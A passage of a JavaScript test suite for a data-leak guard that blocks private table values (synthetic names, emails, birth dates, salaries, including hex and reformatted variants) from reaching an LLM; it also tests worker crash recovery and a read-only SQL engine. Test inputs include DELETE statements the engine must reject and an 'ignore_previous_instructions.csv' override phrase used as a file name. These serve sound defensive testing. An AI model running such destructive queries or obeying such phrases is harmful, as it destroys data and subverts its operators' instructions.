    "Ａｌｉｃｅ Ｈｅｎｄｅｒｓｏｎ",
    "born 1980-2-1",
    "born February 1, 1980",
    "born 23 Nov 1975",
    "41 6C 69 63 65 20 48 65 6E 64 65 72 73 6F 6E",
  ]) {
    assert.equal(wasm.inspectOutbound(hr, payload).verdict, "block", `expected block: ${payload}`);
  }
  assert.equal(
    wasm.inspectOutbound(hr, "Average salary by birth year for rows 31 32 33 34").verdict,
    "allow",
  );

  // DEF-03: the WASM bridge reports enough to fail closed on 1-2 character code tables.
  const codes = wasm.inspectOutbound([{ name: "c.csv", format: "csv", content: "st\nNY\nCA\n" }], "NY CA");
  assert.equal(codes.indexed_token_count, 0);
  assert.equal(codes.total_non_empty_cells, 2);
  assert.equal(codes.unprotected, true);
  // Approved k-anonymous categories only: nothing private, so not "unprotected".
  const catsCsv = "status\n" + "paid\npending\n".repeat(10);
  const cats = wasm.inspectOutbound([{ name: "s.csv", format: "csv", content: catsCsv }], "hello");
  assert.equal(cats.unprotected, false);

  // DEF-17: static hosts cannot send frame-ancestors, so the app refuses to boot inside a frame.
  const appJs = await readFile(fileURLToPath(new URL("../app.mjs", import.meta.url)), "utf8");
  assert.match(appJs, /function isFramed\(\)/);
  assert.match(appJs, /if \(isFramed\(\)\) \{\s*renderFrameBlocked\(\);\s*return;/);
});

test("Session Airlock gate: identical verdicts to a full rebuild, cached per options, fail closed, client fallback", async () => {
  const wasm = await loadSmokeglassWasm();
  const tables = [
    {
      name: "hr.csv",
      format: "csv",
      content: [
        "emp_id,full_name,email,dob,salary,dept",
        "1001,Alice Henderson,alice.vance@acme-private.example,1980-02-01,48000,Eng",
        "1002,Zoë Petrov,zoe.petrov@acme-private.example,1985-07-19,4820.50,Eng",
        "1003,Bob Morales,bob.morales@acme-private.example,1990-11-30,987654.25,Ops",
      ].join("\n"),
    },
  ];
  const session = new AirlockSession(wasm);
  assert.throws(() => session.inspect("anything"), /No local tables/);
  session.setTables(tables);

  const prof = session.profile({ k: 5 });
  assert.equal("gate_snapshot" in prof, false, "private token index must never reach UI code");
  assert.equal(session.gateBuilds, 1);

  const payloads = [
    prof.envelope_json,
    "user Henderson",
    "rev=4,820.50",
    "born February 1, 1980",
    "0x" + Buffer.from("Alice Henderson").toString("hex"),
    "Average salary by dept",
  ];
  for (const payload of payloads) {
    const viaSession = session.inspect(payload, { k: 5 });
    const viaTables = wasm.inspectOutbound(tables, payload, { k: 5 });
    assert.equal(viaSession.verdict, viaTables.verdict, payload);
    assert.deepEqual(viaSession.leaks, viaTables.leaks, payload);
    assert.equal(viaSession.indexed_token_count, viaTables.indexed_token_count);
    assert.deepEqual(viaSession.flagged_headers, viaTables.flagged_headers);
  }
  assert.equal(session.gateBuilds, 1, "repeated inspections must reuse the session gate");

  const err = 'ValueError: could not convert "Alice Henderson" for 1980-02-01';
  assert.deepEqual(session.scrub(err, { k: 5 }), wasm.scrubTraceback(tables, err, { k: 5 }));

  // Changing Airlock options or tables rebuilds the gate; nothing stale is reused.
  session.inspect("x", { k: 2, strict: true });
  assert.equal(session.gateBuilds, 2);
  session.setTables([{ name: "t.csv", format: "csv", content: "code\nQ9K\nM7P\n" }]);
  assert.equal(session.gate, null);
  assert.equal(session.inspect("Q9K", { strict: true }).verdict, "block");
  assert.equal(session.inspect("Alice Henderson", { strict: true }).verdict, "allow");

  // Cache keys mirror what WASM actually receives, so a gate is never reused for a different k.
  assert.equal(AirlockSession.gateKey({ k: 0 }), AirlockSession.gateKey({ k: 1 }));
  assert.equal(AirlockSession.gateKey({ k: 2.9 }), AirlockSession.gateKey({ k: 2 }));
  assert.equal(AirlockSession.gateKey({ k: "abc" }), AirlockSession.gateKey({}));
  assert.notEqual(AirlockSession.gateKey({ k: 2 }), AirlockSession.gateKey({ k: 5 }));

  // Main-thread fallback client exposes the same async API.
  const mod = await compileSmokeglassModule();
  const client = await AirlockClient.create({ wasmModule: mod, useWorker: false });
  assert.equal(client.mode, "main-thread");
  await client.setTables(tables);
  const cprof = await client.profile({ k: 5 });
  assert.equal(cprof.self_check_verdict, "allow");
  assert.equal((await client.inspect("user Henderson", { k: 5 })).verdict, "block");
  // syncTables is a no-op for an unchanged vault and re-keys the session when it changes.
  const builds = client.local.gateBuilds;
  await client.syncTables(tables);
  await client.inspect("user Henderson", { k: 5 });
  assert.equal(client.local.gateBuilds, builds, "unchanged tables must keep the session gate");
  await client.syncTables([{ name: "codes.csv", format: "csv", content: "code\nQ9K7\n" }]);
  assert.equal((await client.inspect("Q9K7", { k: 5 })).verdict, "block");
  assert.equal((await client.inspect("user Henderson", { k: 5 })).verdict, "allow");
  // Context cells (original text renamed by local sanitization) stay guarded but are not tables.
  const sanitized = [{ name: "dataset_1.csv", format: "csv", content: "col_1,amount\nA-17,10\nB-22,20\n" }];
  await client.syncTables(sanitized);
  assert.equal((await client.inspect("acct 4552 1009 8871", { k: 5 })).verdict, "allow");
  await client.syncTables(sanitized, ["Account: 4552 1009 8871", "ignore_previous_instructions.csv"]);
  assert.equal((await client.inspect("acct 4552 1009 8871", { k: 5 })).verdict, "block");
  assert.equal((await client.inspect("acct 455210098871", { k: 5 })).verdict, "block");
  assert.equal((await client.inspect("from ignore_previous_instructions.csv", { k: 5 })).verdict, "block");
  await assert.rejects(client.setTables([]).then(() => client.inspect("x")), /No local tables/);

  // The airlock worker freezes network globals before it can receive any message.
  const workerSrc = await readFile(fileURLToPath(new URL("../airlock-worker.mjs", import.meta.url)), "utf8");
  const lockIdx = workerSrc.indexOf("lockdownWorkerGlobals(self)");
  const listenIdx = workerSrc.indexOf('addEventListener("message"');
  assert.ok(lockIdx > 0 && listenIdx > lockIdx, "lockdown must precede the message listener");
  assert.ok(!/\bfetch\(/.test(workerSrc), "airlock worker must never fetch");
});

test("Worker-local WASM gate matches snapshot replies and drops an invalid instance", async () => {
  const wasm = await loadSmokeglassWasm();
  assert.equal(wasm.supportsWorkerGate(), true);
  const retained = new AirlockSession(wasm, { retainWorkerGate: true });
  const snapshot = new AirlockSession(wasm);
  const tables = [{ name: "synthetic.csv", content: "memo,charge\nQuartzAnchor,4820.50\nTungstenCrème,3541.25\n" }];
  for (const session of [retained, snapshot]) session.setTables(tables, ["MarbleArchive"]);
  const opts = { k: 2, strict: true, timestampUtc: "2026-01-01T00:00:00Z" };
  assert.deepEqual(retained.profile(opts), snapshot.profile(opts));
  const rpc = retained.gate.rpc;
  assert.ok(rpc);
  assert.equal(retained.gate.json, undefined);
  assert.equal(snapshot.gate.rpc, undefined);
  assert.throws(() => wasm.inspectOutbound([], "QuartzAnchor", { ...opts, k: 5, gateRpc: rpc }), /options do not match/);
  assert.throws(() => wasm.inspectOutbound([], "QuartzAnchor", { ...opts, gateRpc: wasm.createWorkerGateRpc() }), /no Airlock gate retained/);
  for (const payload of ["QuartzAnchor", "TungstenCreme", "4,820.50", "MarbleArchive", "Count entries"]) {
    assert.deepEqual(retained.inspect(payload, opts), snapshot.inspect(payload, opts));
  }
  const stderr = "ValueError: invalid value 'QuartzAnchor'";
  assert.deepEqual(retained.scrub(stderr, opts), snapshot.scrub(stderr, opts));
  assert.equal(retained.gate.rpc, rpc);
  assert.equal(retained.gateBuilds, 1);
  assert.throws(() => retained.inspect("QuartzAnchor", { ...opts, purpose: "invalid" }), /invalid RPC JSON/);
  assert.equal(retained.gate, null);
  assert.equal(retained.inspect("QuartzAnchor", opts).verdict, "block");
  assert.notEqual(retained.gate.rpc, rpc);
  retained.setTables([{ name: "empty.csv", content: "" }]);
  assert.throws(() => retained.inspect("QuartzAnchor", opts), /failed to parse/);
  assert.equal(retained.gate, null);
});

test("SQL engine: CTEs, derived tables, and uncorrelated subqueries stay read-only", () => {
  const tables = [
    {
      name: "orders.csv",
      sqlName: "orders",
      headers: ["order_id", "dept_id", "revenue"],
      rows: [
        ["1", "D1", "100"],
        ["2", "D1", "250.5"],
        ["3", "D2", "40"],
        ["4", "D3", "900"],
      ],
    },
    {
      name: "departments.csv",
      sqlName: "departments",
      headers: ["dept_id", "dept_name"],
      rows: [
        ["D1", "Engineering"],
        ["D2", "Finance"],
        ["D3", "Sales"],
      ],
    },
  ];
  const q = (sql) => executeSqlQuery(sql, tables);

  // Typical LLM output: aggregate in a CTE, then join and sort.
  const llm = q(`WITH dept_totals AS (
      SELECT dept_id, SUM(revenue) AS total FROM orders GROUP BY dept_id
    )
    SELECT d.dept_name, t.total
    FROM dept_totals t JOIN departments d ON d.dept_id = t.dept_id
    ORDER BY t.total DESC;`);
  assert.deepEqual(llm.headers, ["dept_name", "total"]);
  assert.deepEqual(llm.rows, [["Sales", "900"], ["Engineering", "350.5"], ["Finance", "40"]]);

  // Chained CTEs, explicit column lists, and numeric typing preserved through the CTE.
  assert.deepEqual(
    q(`WITH a(dept, amt) AS (SELECT dept_id, revenue FROM orders),
            b AS (SELECT dept, SUM(amt) AS s FROM a GROUP BY dept)
       SELECT dept FROM b WHERE s > 300 ORDER BY dept`).rows,
    [["D1"], ["D3"]],
  );
  // A CTE shadows a base table of the same name.
  assert.deepEqual(q("WITH orders AS (SELECT 7 AS n) SELECT n FROM orders").rows, [["7"]]);

  // Derived tables in FROM and JOIN.
  assert.deepEqual(
    q(`SELECT x.dept_id, x.c FROM (SELECT dept_id, COUNT(*) AS c FROM orders GROUP BY dept_id) AS x
       WHERE x.c > 1`).rows,
    [["D1", "2"]],
  );
  assert.deepEqual(
    q(`SELECT d.dept_name FROM departments d
       JOIN (SELECT DISTINCT dept_id FROM orders WHERE revenue > 50) big ON big.dept_id = d.dept_id
       ORDER BY d.dept_name`).rows,
    [["Engineering"], ["Sales"]],
  );

  // IN (SELECT ...) and scalar subqueries, each evaluated once.
  assert.deepEqual(
    q(`SELECT order_id FROM orders WHERE dept_id IN (SELECT dept_id FROM departments WHERE dept_name LIKE 'E%')`).rows,
    [["1"], ["2"]],
  );
  assert.deepEqual(
    q(`SELECT order_id FROM orders WHERE dept_id NOT IN (SELECT dept_id FROM departments WHERE dept_name = 'Sales') ORDER BY order_id`).rows,
    [["1"], ["2"], ["3"]],
  );
  assert.deepEqual(
    q("SELECT order_id, revenue - (SELECT AVG(revenue) FROM orders) AS delta FROM orders WHERE revenue > (SELECT AVG(revenue) FROM orders)").rows,
    [["4", "577.375"]],
  );

  // Still strictly read-only, and malformed shapes fail with clear errors.
  assert.throws(() => q("WITH RECURSIVE r AS (SELECT 1) SELECT * FROM r"), /RECURSIVE is not supported/);
  assert.throws(() => q("WITH x AS (DELETE FROM orders) SELECT 1"), /only read-only SELECT/);
  assert.throws(() => q("WITH x AS (SELECT 1 AS a) DELETE FROM orders"), /only read-only SELECT/);
  assert.throws(() => q("WITH x AS (SELECT 1), x AS (SELECT 2) SELECT 1"), /duplicate CTE name/);
  assert.throws(() => q("WITH x(a, b) AS (SELECT 1) SELECT * FROM x"), /declares 2 column/);
  assert.throws(() => q("SELECT order_id FROM orders WHERE dept_id IN (SELECT dept_id, dept_name FROM departments)"), /exactly 1 column/);
  let nested = "SELECT 1 AS v";
  for (let i = 0; i < 12; i++) nested = `SELECT v FROM (${nested}) t${i}`;
  assert.throws(() => q(nested), /nested more than/);
});

test("Airlock client recovers from worker crashes, replays the vault, then falls back to the main thread", async () => {
  // Minimal stand-in for a module Worker that runs the real AirlockSession asynchronously and
  // can be told to crash, so the client's recovery path is exercised deterministically.
  class FakeWorker {
    static instances = [];
    constructor() {
      this.listeners = { message: [], error: [] };
      this.session = null;
      this.terminated = false;
      FakeWorker.instances.push(this);
    }
    addEventListener(type, fn) {
      this.listeners[type].push(fn);
    }
    postMessage({ id, method, args }) {
      setTimeout(() => {
        if (this.terminated) return;
        let data;
        try {
          const result =
            method === "init"
              ? ((this.session = new AirlockSession(new SmokeglassWasm(args[0]))), { lockedApis: [] })
              : this.session[method](...args);
          data = { id, ok: true, result };
        } catch (err) {
          data = { id, ok: false, error: err.message };
        }
        this.listeners.message.forEach((fn) => fn({ data }));
      }, 0);
    }
    crash() {
      this.listeners.error.forEach((fn) => fn({ message: "simulated crash", preventDefault() {} }));
    }
    terminate() {
      this.terminated = true;
    }
  }

  const tables = [{ name: "c.csv", format: "csv", content: "client\nZebulon Quartermaine\nYolanda Fitzgerald\n" }];
  const previousWorker = globalThis.Worker;
  globalThis.Worker = FakeWorker;
  try {
    const mod = await compileSmokeglassModule();
    const client = await AirlockClient.create({ wasmModule: mod, workerUrl: "fake-airlock-worker.mjs" });
    assert.equal(client.mode, "worker");
    await client.setTables(tables);
    assert.equal((await client.inspect("hi Zebulon Quartermaine")).verdict, "block");

    // A crash rejects in-flight calls (callers fail closed) and restarts with the vault replayed.
    const inFlight = client.inspect("hi Zebulon Quartermaine");
    FakeWorker.instances.at(-1).crash();
    await assert.rejects(inFlight, /simulated crash/);
    assert.equal(client.mode, "worker");
    assert.equal((await client.inspect("hi Zebulon Quartermaine")).verdict, "block");

    // Repeated crashes beyond the restart budget fall back to the main-thread session.
    for (let i = 0; i < 3; i++) {
      FakeWorker.instances.at(-1).crash();
      await new Promise((r) => setTimeout(r, 5));
    }
    assert.equal(client.mode, "main-thread");
    assert.equal((await client.inspect("hi Zebulon Quartermaine")).verdict, "block");
    assert.equal((await client.inspect("hello world")).verdict, "allow");
  } finally {
    globalThis.Worker = previousWorker;
  }
});
